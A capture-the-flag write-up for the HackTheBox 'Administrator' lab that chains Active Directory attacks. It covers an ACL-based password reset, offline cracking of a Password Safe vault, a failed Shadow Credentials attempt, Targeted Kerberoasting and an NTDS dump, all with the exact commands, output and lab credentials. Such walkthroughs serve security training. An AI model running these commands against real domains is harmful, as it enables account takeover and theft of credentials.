# 🧑‍💼 HTB Administrator

```
Machine Information:
Administrator is a Medium difficulty Windows Active Directory machine centered around chained ACL abuse across multiple accounts. Starting from low-privileged credentials, a GenericAll right is abused to reset another user's password. Further enumeration uncovers a password-protected Password Safe (.psafe3) database on a share, which is cracked offline and reveals credentials for several additional users, including one holding GenericWrite over another account. An initial Shadow Credentials (PKINIT) attempt against that account fails because the domain has no AD CS deployment capable of Kerberos certificate authentication, so the GenericWrite is instead abused via a Targeted Kerberoasting attack, recovering the target's password after cracking. That account's privileges are then leveraged to perform a full NTDS extraction, compromising the domain.
```

# 📝 Summary

[#-summary](#-summary)

Administrator is a medium difficulty machine that focuses on chained Active Directory ACL abuse, Password Safe cracking, Shadow Credentials limitations, and Targeted Kerberoasting.

- Starting with `olivia`'s credentials, BloodHound-style enumeration shows she holds `GenericAll` over `michael`, allowing a direct password reset via `net rpc password`.
- Further share enumeration uncovers a `backup.psafe3` Password Safe database. Its master password is cracked offline with `john` (`pwsafe2john` + rockyou), recovering `tekieromucho`.
- Opening the vault reveals credentials for several more domain users, including `emily` (owner of the first flag).
- `emily` holds `GenericWrite` over `ethan`. An initial attempt to abuse this via Shadow Credentials (adding a certificate to `msDS-KeyCredentialLink` with `pywhisker`, then authenticating via PKINIT with `certipy`) fails: the domain has no AD CS deployment with a certificate suitable for Kerberos smart-card authentication, so PKINIT returns `KDC_ERR_PADATA_TYPE_NOSUPP`. A fallback attempt over LDAPS/Schannel also fails, since the DC isn't serving a working LDAPS listener either.
- Pivoting to a **Targeted Kerberoasting** attack against `ethan` (using the same `GenericWrite` right to add a fake SPN) succeeds: the recovered TGS hash is cracked offline, revealing the password `limpbizkit`.
- With `ethan`'s credentials, `secretsdump.py` is run against the domain and successfully extracts the full NTDS database, completing domain compromise.

# 🔑 Abusing GenericAll — olivia ➜ michael

[#-abusing-genericall--olivia--michael](#-abusing-genericall--olivia--michael)

With `olivia`'s credentials and a known `GenericAll` right over `michael` (identified via BloodHound), her password can be reset directly:

```
net rpc password "michael" "newpass" -U "administrator.htb"/"olivia"%"ichliebedich" -S "dc.administrator.htb"
```

# 🔓 Cracking the Password Safe Database

[#-cracking-the-password-safe-database](#-cracking-the-password-safe-database)

A `backup.psafe3` file was recovered from an accessible share. Password Safe databases use a single master password to encrypt all stored entries, so the master password is extracted and cracked offline:

```
pwsafe2john Backup.psafe3 > hash.txt
john --format=pwsafe --wordlist=/home/kali/Desktop/rockyou.txt hash.txt

Backu:tekieromucho
```

Unlocking the vault with the recovered master password (`tekieromucho`) reveals stored credentials for several domain users, including:

```
emily : UXLCI5iETUsIBoFVTj8yQFKoHjXmb
```

Emily's account holds the first user flag.

# ❌ Shadow Credentials Attempt (Dead End)

[#-shadow-credentials-attempt-dead-end](#-shadow-credentials-attempt-dead-end)

BloodHound shows `emily` holds `GenericWrite` over `ethan`. The first attempt to abuse this was Shadow Credentials — adding an attacker-controlled certificate to Ethan's `msDS-KeyCredentialLink` attribute, then authenticating as him via PKINIT:

```
pywhisker -d "administrator.htb" -u "emily" -p 'UXLCI5iETUsIBoFVTj8yQFKoHjXmb' --target "ethan" --action "add"

[+] Updated the msDS-KeyCredentialLink attribute of the target object
[+] Saved PFX (#PKCS12) certificate & key at path: ufwaj5AO.pfx
[*] Must be used with password: LhjwHJjHUKimfAPmHlCe
```

Attempting to request a TGT with the resulting certificate fails:

```
certipy auth -pfx ufwaj5AO.pfx -password 'LhjwHJjHUKimfAPmHlCe' -dc-ip 10.129.98.58 -username ethan -domain administrator.htb

[-] Got error while trying to request TGT: Kerberos SessionError: KDC_ERR_PADATA_TYPE_NOSUPP(KDC has no support for padata type)
```

This error indicates the domain's KDC has no certificate suitable for Kerberos/smart-card authentication (no functioning AD CS deployment), so PKINIT cannot succeed regardless of a valid shadow credential. A fallback attempt to authenticate the same certificate over LDAPS/Schannel also failed, as the DC's LDAPS listener (636) isn't properly configured either:

```
certipy auth -pfx ufwaj5AO.pfx -password 'LhjwHJjHUKimfAPmHlCe' -dc-ip 10.129.98.58 -username ethan -domain administrator.htb -ldap-shell

[-] Failed to connect to LDAP server: socket ssl wrapping error: [Errno 104] Connection reset by peer
```

**Shadow Credentials is a dead end on this domain** — the same `GenericWrite` right needed a different attack path.

# 🎯 Targeted Kerberoasting — emily ➜ ethan

[#-targeted-kerberoasting--emily--ethan](#-targeted-kerberoasting--emily--ethan)

Since `emily` holds `GenericWrite` over `ethan`, a temporary SPN can instead be written onto his account to make it Kerberoastable:

```
targetedKerberoast.py -d administrator.htb -u emily -p 'UXLCI5iETUsIBoFVTj8yQFKoHjXmb' --dc-ip 10.129.98.58
```

The resulting TGS hash is cracked offline:

```
hashcat -m 13100 ethan_hash.txt /home/kali/Desktop/rockyou.txt

ethan : limpbizkit
```

# 👑 Domain Compromise

[#-domain-compromise](#-domain-compromise)

With `ethan`'s recovered credentials, a full NTDS extraction is performed directly against the domain controller:

```
secretsdump.py ethan:'limpbizkit'@dc.administrator.htb
```

This successfully dumps the domain's NTDS database, including the Administrator's NT hash, completing full domain compromise.
